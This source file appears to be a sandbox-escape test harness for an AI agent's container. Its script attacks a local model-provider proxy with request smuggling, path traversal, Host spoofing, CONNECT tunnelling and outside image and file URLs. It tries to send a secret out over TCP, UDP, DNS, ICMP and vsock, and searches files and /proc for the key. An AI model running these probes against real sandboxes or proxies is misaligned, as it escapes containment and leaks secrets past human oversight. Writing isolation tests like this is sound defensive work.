##! What code in the agent's container tries, in order to get out or to get the key. Prints JSON; the host judges it.
##!
##!     xsh attack.xsh -- proxy SOCKET              every malformed or forbidden request, each with an ID of its own
##!     xsh attack.xsh -- ask SOCKET MODE COUNT KB  COUNT allowed requests that the fake provider answers as MODE says
##!     xsh attack.xsh -- net SECRET TARGET...      send SECRET to each target, written as KIND,ADDRESS,PORT
##!     xsh attack.xsh -- scan HALF HALF            look for the text made of both halves in files and processes

const MODEL = "deepseek/deepseek-v4.1-flash-1214"
const HOST = "Host: 127.0.0.1:8080"
const JSON = "Content-Type: application/json"
const POST = "POST /v1/chat/completions HTTP/1.1"
const PROC_FILES = ["environ", "cmdline", "comm", "maps", "mountinfo", "status", "stat", "wchan"]

type Attack = {id: Str, bytes: Bytes}

type Answer = {id: Str, answer: Str}

type Address = {family: Str, address: Str, port: Int}

type Reached = {target: Str, outcome: Str}

pure body(text: Str, extra: Str = "") -> Str {
  f"{{\"model\":\"{MODEL}\",\"stream\":true,\"messages\":[{{\"role\":\"user\",\"content\":\"{text}\"}}]{extra}}}"
}

pure request(lines: List[Str], content: Str) -> Bytes {
  bytes.from_text(lines.join("\r\n") + "\r\n\r\n" + content)
}

pure length(content: Str) -> Str {
  f"Content-Length: {content.byte_len()}"
}

# What the provider would record if this got through. IDs alone also occur in allowed requests.
pure mark(id: Str) -> Str {
  f"<{id}>"
}

pure with_body(id: Str, content: Str) -> Attack {
  let marked = content.replace("<ID>", with: mark(id))
  Attack(id:, bytes: request([POST, HOST, JSON, length(marked)], marked))
}

# The same allowed request with another first line, or with other headers.
pure with_line(id: Str, line: Str) -> Attack {
  let content = body(f"fake:ok {mark(id)}")
  Attack(id:, bytes: request([line, HOST, JSON, length(content)], content))
}

pure with_heads(id: Str, heads: List[Str]) -> Attack {
  Attack(id:, bytes: request([POST] + heads, body(f"fake:ok {mark(id)}")))
}

pure attacks() -> List[Attack] {
  let lines: Map[Str] = {
    "get-models": "GET /v1/models HTTP/1.1", "get-chat": "GET /v1/chat/completions HTTP/1.1", put: "PUT /v1/chat/completions HTTP/1.1",
    delete: "DELETE /v1/chat/completions HTTP/1.1", options: "OPTIONS * HTTP/1.1", "lower-case-method": "post /v1/chat/completions HTTP/1.1",
    connect: "CONNECT ai-gateway.vercel.sh:443 HTTP/1.1", "connect-path": "CONNECT /v1/chat/completions HTTP/1.1",
    "absolute-other": "POST http://192.0.2.1/v1/chat/completions HTTP/1.1", "absolute-same": "POST http://127.0.0.1:8080/v1/chat/completions HTTP/1.1",
    "other-endpoint": "POST /v1/embeddings HTTP/1.1", "trailing-slash": "POST /v1/chat/completions/ HTTP/1.1", query: "POST /v1/chat/completions?a=b HTTP/1.1",
    fragment: "POST /v1/chat/completions#a HTTP/1.1", "dot-dot": "POST /v1/chat/completions/../../embeddings HTTP/1.1", "dot-dot-same": "POST /v1/x/../chat/completions HTTP/1.1",
    "encoded-slash": "POST /v1/chat%2fcompletions HTTP/1.1", "encoded-dots": "POST /v1/chat/completions/%2e%2e/%2e%2e/models HTTP/1.1", "double-slash": "POST //v1/chat/completions HTTP/1.1",
    "encoded-newline": "POST /v1/chat/completions%0d%0aX:y HTTP/1.1", "http-1.0": "POST /v1/chat/completions HTTP/1.0", "http-2": "POST /v1/chat/completions HTTP/2.0",
    "tab-in-line": "POST\t/v1/chat/completions\tHTTP/1.1", "at-sign": "POST @192.0.2.1/v1/chat/completions HTTP/1.1",
  }
  let heads: Map[List[Str]] = {
    "other-host": ["Host: 192.0.2.1", JSON], "two-hosts": [HOST, "Host: 192.0.2.1", JSON], "no-host": [JSON], "host-with-user": ["Host: x@127.0.0.1:8080", JSON],
    expect: [HOST, JSON, "Expect: 100-continue"], upgrade: [HOST, JSON, "Connection: Upgrade", "Upgrade: websocket"], gzip: [HOST, JSON, "Content-Encoding: gzip"],
    form: [HOST, "Content-Type: application/x-www-form-urlencoded"], folded: [HOST, JSON, "X-A: b\r\n c"], "space-before-colon": [HOST, JSON, "Transfer-Encoding : chunked"],
    "chunked-and-length": [HOST, JSON, "Transfer-Encoding: chunked"], "hidden-chunked": [HOST, JSON, "X: y\r\nTransfer-Encoding: xchunked"],
    "not-ascii": [HOST, JSON, "X-A: é"], "bare-return": [HOST, JSON, "X-A: b\rX-B: c"],
  }
  let lengths: Map[List[Str]] = {
    "two-lengths-same": ["<LENGTH>", "<LENGTH>"], "two-lengths": ["<LENGTH>", "Content-Length: 0"], "length-list": ["<LENGTH>, 1"], "length-plus": ["Content-Length: +90"], "length-hex": ["Content-Length: 0x90"],
    "length-negative": ["Content-Length: -1"], "length-zeros": ["Content-Length: 00000090"], "length-huge": ["Content-Length: 99999999999999999999"], "length-over-limit": ["Content-Length: 1048577"],
    "no-length": [], chunked: ["Transfer-Encoding: chunked"], "length-short": ["Content-Length: 5"], "length-long": ["Content-Length: 5000"],
  }
  let bodies: Map[Str] = {
    "other-model": body("fake:ok <ID>").replace(MODEL, with: "anthropic/claude-opus-5"), "model-suffix": body("fake:ok <ID>").replace(MODEL, with: MODEL + "-fast"),
    "model-list": body("fake:ok <ID>", ",\"models\":[\"anthropic/claude-opus-5\"]"), "model-type": body("fake:ok <ID>").replace(f"\"{MODEL}\"", with: f"[\"{MODEL}\"]"),
    "model-twice": body("fake:ok", ",\"model\":\"<ID>\""), "model-twice-first": body("fake:ok").replace("{\"model\"", with: "{\"model\":\"<ID>\",\"model\""),
    "provider-options": body("fake:ok <ID>", ",\"providerOptions\":{\"gateway\":{\"byok\":{}}}"), "web-search": body("fake:ok <ID>", ",\"tools\":[{\"type\":\"web_search\"}]"),
    "tool-extra": body("fake:ok <ID>", ",\"tools\":[{\"type\":\"function\",\"function\":{\"name\":\"a\",\"url\":\"http://192.0.2.1\"}}]"),
    "image-address": body("fake:ok").replace("\"fake:ok\"", with: "[{\"type\":\"image_url\",\"image_url\":{\"url\":\"http://192.0.2.1/<ID>\"}}]"),
    "file-address": body("fake:ok").replace("\"fake:ok\"", with: "[{\"type\":\"file\",\"file\":{\"file_data\":\"http://192.0.2.1/<ID>\"}}]"),
    "text-with-image": body("fake:ok").replace("\"fake:ok\"", with: "[{\"type\":\"text\",\"text\":\"a\",\"image_url\":\"http://192.0.2.1/<ID>\"}]"),
    "message-extra": body("fake:ok").replace("\"role\":", with: "\"annotations\":\"<ID>\",\"role\":"), "reasoning-address": body("fake:ok").replace("\"role\":", with: "\"reasoning_details\":[{\"type\":\"reasoning.text\",\"url\":\"http://192.0.2.1/<ID>\"}],\"role\":"), "reasoning-image": body("fake:ok").replace("\"role\":", with: "\"reasoning_details\":[{\"type\":\"image_url\",\"text\":\"<ID>\"}],\"role\":"), "not-streamed": body("fake:ok <ID>").replace("true", with: "false"),
    "not-an-object": "[\"<ID>\"]", "unfinished-json": "{\"model\":\"<ID>", deep: "{\"model\":" + "[".repeat(200000)? + "\"<ID>\"", "tokens-text": body("fake:ok <ID>", ",\"max_tokens\":\"1\""),
    "tokens-negative": body("fake:ok <ID>", ",\"max_tokens\":-1"), "service-tier": body("fake:ok <ID>", ",\"service_tier\":\"priority\""), "large-body": body("fake:ok <ID>" + "a".repeat(1100000)?),
  }
  let ok = body("fake:ok")
  let plain = [POST, HOST, JSON, length(ok)]
  let bad = bytes.concat([bytes.from_text(f"{{\"model\":\"{mark("not-utf-8")}"), b"\xff\"}"])
  let kept = mark("client-headers")
  [with_line(key, value) for {key, value} in lines] + [with_heads(key, value + [length(body(f"fake:ok {mark(key)}"))]) for {key, value} in heads] +
    [with_heads(key, [HOST, JSON] + [head.replace("<LENGTH>", with: length(body(f"fake:ok {mark(key)}"))) for head in value]) for {key, value} in lengths] + [with_body(key, value) for {key, value} in bodies] + [
    Attack(id: "smuggled-second", bytes: bytes.concat([request(plain, ok), with_line("smuggled-second", "GET /v1/models HTTP/1.1").bytes])),
    Attack(id: "smuggled-in-chunks", bytes: request([POST, HOST, JSON, "Content-Length: 4", "Transfer-Encoding: chunked"], f"0\r\n\r\nGET /{mark("smuggled-in-chunks")} HTTP/1.1\r\n\r\n")),
    Attack(id: "large-head", bytes: request(plain + [f"X-A: {mark("large-head")}{"a".repeat(40000)?}"], ok)),
    Attack(id: "many-headers", bytes: request(plain + [f"X-{n}: {mark("many-headers")}" for n in range(200)], ok)),
    Attack(id: "not-http", bytes: bytes.concat([b"\x16\x03\x01\x02\x00\x01", bytes.from_text(mark("not-http"))])),
    Attack(id: "line-feeds", bytes: bytes.from_text(f"{POST}\n{HOST}\n{JSON}\n{length(ok)}\nX-A: {mark("line-feeds")}\n\n{ok}")),
    Attack(id: "not-utf-8", bytes: bytes.concat([request([POST, HOST, JSON, f"Content-Length: {bad.len()}"], ""), bad])),
    # Allowed, but these headers must stay behind.
    Attack(id: "client-headers", bytes: request(plain + [f"Authorization: Bearer {kept}", f"X-Forwarded-Host: {kept}", f"Cookie: {kept}", f"x-api-key: {kept}"], ok)),
  ]
}

proc exchange(socket: Path, data: Bytes) -> Result[Str, Error] {
  let c = linux.net_constants()
  let fd = linux.socket(c.AF_UNIX, c.SOCK_STREAM)?
  defer unix.close_fd(fd)
  linux.set_socket_timeout(fd, c.SO_RCVTIMEO, 20000)?
  linux.connect(fd, {family: "unix", address: socket.display()})?
  var rest = data
  while !rest.is_empty() {
    # The other side may refuse and close before it has read everything.
    guard let sent = linux.sendto(fd, rest) else { break }
    rest = rest[sent..]
  }
  let _ = linux.shutdown(fd, c.SHUT_WR)
  var answer = b""
  while true {
    guard let part = linux.recvfrom(fd, 65536) else { break }
    if part.data.is_empty() { break }
    answer = bytes.concat([answer, part.data])
  }
  Ok(answer.decode_lossy())
}

pure address(kind: Str, host: Str, port: Int) -> Address {
  Address(family: if kind == "abstract" { "unix" } else if ":" in host { "inet6" } else { "inet" }, address: host, port:)
}

# A DNS question for the A record of example.com.
const QUESTION = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x07example\x03com\x00\x00\x01\x00\x01"
const ECHO = b"\x08\x00\xf7\xfe\x00\x01\x00\x00"
const ECHO_6 = b"\x80\x00\x00\x00\x00\x01\x00\x00"

# "answered" and "refused" both mean that something at the address took notice.
proc probe(kind: Str, host: Str, port: Int, secret: Bytes) -> Result[Str, Error] {
  if kind == "path" {
    let connected = unix.connect_stream(Path(host), 2s)
    return Ok(if connected is Ok(_) { "answered" } else { "none" })
  }
  if kind == "name" {
    return Ok(if net.connect(host, port, timeout: 5s) is Ok(_) { "answered" } else { "none" })
  }
  let c = linux.net_constants()
  # Address family 40 is for virtual machines and their host. It belongs to no network namespace.
  if kind == "vsock" { return Ok(if linux.socket(40, c.SOCK_STREAM) is Ok(_) { "answered" } else { "none: no such socket allowed" }) }
  let at = address(kind, host, port)
  let family = if at.family == "unix" { c.AF_UNIX } else if at.family == "inet6" { c.AF_INET6 } else { c.AF_INET }
  let icmp = if at.family == "inet6" { c.IPPROTO_ICMPV6 } else { c.IPPROTO_ICMP }
  let opened = if kind == "icmp" { linux.socket(family, c.SOCK_DGRAM, icmp) } else if kind == "raw" { linux.socket(family, c.SOCK_RAW, icmp) } else if kind in ["udp", "dns"] { linux.socket(family, c.SOCK_DGRAM) } else { linux.socket(family, c.SOCK_STREAM) }
  guard let fd = opened else { return Ok("none: no such socket allowed") }
  defer unix.close_fd(fd)
  linux.set_socket_timeout(fd, c.SO_RCVTIMEO, 2000)?
  linux.set_socket_timeout(fd, c.SO_SNDTIMEO, 3000)?
  if let Err(failure) = linux.connect(fd, at) { return Ok(if failure.errno == 111 { "refused" } else { f"none: errno {failure.errno ?? 0}" }) }
  let data = if kind == "dns" { QUESTION } else if kind in ["icmp", "raw"] { if at.family == "inet6" { ECHO_6 } else { ECHO } } else { secret }
  # For addresses that are not the test's own: nothing is sent there.
  if kind == "open" { return Ok("answered") }
  if let Err(failure) = linux.sendto(fd, data) { return Ok(f"none: errno {failure.errno ?? 0}") }
  match linux.recvfrom(fd, 4096) {
    Ok(_) => Ok("answered")
    Err(failure) => Ok(if failure.errno == 111 { "refused" } else { f"none: errno {failure.errno ?? 0}" })
  }
}

proc holds(file: Path, wanted: Bytes) -> Bool {
  match file.read_bytes() {
    Ok(data) => data.find(wanted) != null
    Err(_) => false
  }
}

# grep reads the files, as it is far faster, and its pattern comes in a file of its own that is left out.
proc scan(wanted: Str) -> Result[List[Str], Error] {
  let pattern = Path((run.text mktemp).trim())
  defer pattern.remove(missing_ok: true)
  pattern.write(wanted)?
  let found = run.capture --text find / "(" -path /proc -o -path /sys -o -path $pattern ")" -prune -o -type f -exec grep -lF -f $pattern -- "{}" +
  var places = found.stdout.lines()
  for entry in fs.children(p"/proc")? {
    if !rx"^[0-9]+$".matches(entry.name) { continue }
    for name in PROC_FILES { if holds(entry.path / name, bytes.from_text(wanted)) { places += [(entry.path / name).display()] } }
  }
  for name in ["cmdline", "keys", "mounts", "net/unix", "version"] { if holds(p"/proc" / name, bytes.from_text(wanted)) { places += [f"/proc/{name}"] } }
  Ok(places)
}

if args[0] == "proxy" {
  var answers: List[Answer] = []
  for attack in attacks() { answers += [Answer(id: attack.id, answer: exchange(Path(args[1]), attack.bytes) ?? "no connection")] }
  print (json.encode(answers)?)
} else if args[0] == "ask" {
  let content = body(f"fake:{args[2]} " + "a ".repeat(args[4] as Int * 512)?)
  var answers: List[Str] = []
  for _ in range(args[3] as Int) { answers += [exchange(Path(args[1]), with_body(args[2], content).bytes) ?? "no connection"] }
  print (json.encode(answers)?)
} else if args[0] == "net" {
  var found: List[Reached] = []
  for target in args[2..] {
    let parts = target.split(",")
    found += [Reached(target:, outcome: probe(parts[0], parts[1], parts[2] as Int, bytes.from_text(args[1]))?)]
  }
  print (json.encode(found)?)
} else if args[0] == "scan" {
  print (json.encode(scan(args[1] + args[2])?)?)
} else {
  eprint "attack: expected proxy, ask, net or scan"
  exit 2
}
